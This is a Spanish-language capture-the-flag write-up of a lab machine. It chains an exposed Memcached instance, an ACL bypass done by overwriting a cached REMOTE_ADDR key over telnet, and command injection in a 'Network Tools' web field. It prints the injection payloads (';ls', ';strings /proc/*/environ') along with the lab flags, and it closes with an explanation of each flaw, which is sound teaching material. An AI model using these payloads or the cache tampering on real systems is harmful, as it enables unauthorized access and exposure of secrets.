
## 1. Reconocimiento (Nmap)

Se inicia con un escaneo de puertos:

**Salida:**
```
Not shown: 65533 closed ports
PORT        STATE SERVICE
10888/tcp   open  unknown
11211/tcp   open  memcache
```

Al realizar un segundo escaneo con detección de versión, se obtiene información más detallada de los servicios:

**Salida:**
```
PORT      STATE SERVICE   VERSION
10888/tcp open  http      nginx
|_http-title: Network Tools
11211/tcp open  memcached Memcached 1.5.12 (uptime 3260 seconds)
```

Se identifican dos servicios de interés: un sitio web ("Network Tools") en el puerto 10888 y una instancia de Memcached en el puerto 11211.

## 2. Explotación de Memcached (Metasploit)

Se utiliza `msfconsole` para verificar si existe algún módulo disponible contra el servicio Memcached detectado:

![msf_console](msf_console.png)

Se revisan las opciones que trae el módulo por defecto y se configuran con los datos correspondientes al objetivo:

![excute_exploit](excute_exploit.png)

Al ejecutar el exploit se obtiene la primera flag:

**Flag:** `ETSCTF_8a2c2104e528d3183669477f6a367105`

## 3. Enumeración web

Se revisa el sitio web en busca de algo relevante y aparece el siguiente mensaje:

> "These utilities are only available to authorized IP's only. If you need access to this page contact the administrator to update the ACL."

![page](page.png)

Esto indica que es necesario modificar la ACL del servicio para que la IP del atacante quede autorizada y pueda acceder a los recursos restringidos.

## 4. Modificación de la ACL vía Telnet

Se establece conexión directa con el servicio Memcached por medio de Telnet:

**Comando:**
```bash
telnet 10.0.100.142 11211
```

Dentro de la sesión, se sobrescribe la clave `REMOTE_ADDR` almacenada en Memcached con la IP propia, de forma que el servicio la reconozca como autorizada:

**Comando:**
```
set REMOTE_ADDR 0 3700 10
<nuestra ip>
```

**Salida:**
```
STORED
```

Al actualizar la página se obtiene acceso a los recursos antes restringidos, junto con dos flags adicionales:

![update_page](update_page.png)

**Flag:** `ETSCTF_6c1f5ac2df829f0141124fcf6fb94390`
**Flag:** `ETSCTF_3f6e5b24283eb7d0450ced57471d34ac`

## 5. Command Injection

Una vez dentro de la herramienta, se identifica un campo de texto vulnerable a inyección de comandos.

### 5.1 Listado del sistema de archivos

**Comando:**
```
;ls -la ../../../..
```

**Flag:** `ETSCTF_901a6a049cd0f33fd124f7aba765496c`

### 5.2 Variables de entorno

**Comando:**
```
;strings /proc/*/environ | grep ETSCTF
```

**Flag:** `ETSCTF_e52d52191badcffb2c7e20076a5de425`

### 5.3 Búsqueda adicional

**Comando:**
```
;strings * | grep ETSCTF
```

> [!warning]
> Esta consulta genera un error en la aplicación, y es precisamente ese error el que revela la siguiente flag.

**Flag:** `ETSCTF_cba876e14fefed4646c123dc9291aa68`

### 5.4 Flag de root

**Comando:**
```
;ls ~
```

**Flag:** `ETSCTF_6cb83c6be1cafd5e8a936f353526b96e`

## 6. Conclusión

**Explicación de la vulnerabilidad**

La máquina combina tres fallos encadenados:

1. **Memcached expuesto sin autenticación.** Memcached, por diseño, no requiere credenciales para conectarse ni para leer/escribir datos — cualquiera que alcance el puerto 11211 puede interactuar con él directamente (como se hizo con `telnet`). Al estar expuesto sin restricciones de red ni autenticación, se convierte en un punto de entrada tanto para explotación directa (el módulo de Metasploit) como para manipulación de datos.
2. **Control de acceso (ACL) basado en un valor confiable del lado del cliente.** La aplicación web de “Network Tools” decide si una IP está autorizada consultando la clave `REMOTE_ADDR` almacenada en Memcached, en lugar de validar la IP real de la conexión a nivel de servidor/red. Como Memcached no protege sus datos, basta con sobrescribir esa clave (`set REMOTE_ADDR ...`) para que la aplicación “confíe” en que la IP del atacante está autorizada. Esto es un fallo clásico de **control de acceso roto**: la decisión de seguridad depende de un dato que el propio atacante puede modificar.
3. **Inyección de comandos (Command Injection) en la herramienta de red.** Una vez dentro, el campo de texto de la herramienta pasa la entrada del usuario directamente a una llamada del sistema sin sanitizarla, permitiendo anteponer `;` para encadenar comandos arbitrarios del sistema operativo (listar directorios, leer variables de entorno, buscar archivos). Esto da ejecución de comandos con los privilegios del proceso que corre la aplicación, lo cual explica por qué fue posible leer archivos fuera del directorio esperado e incluso llegar hasta el home de root.
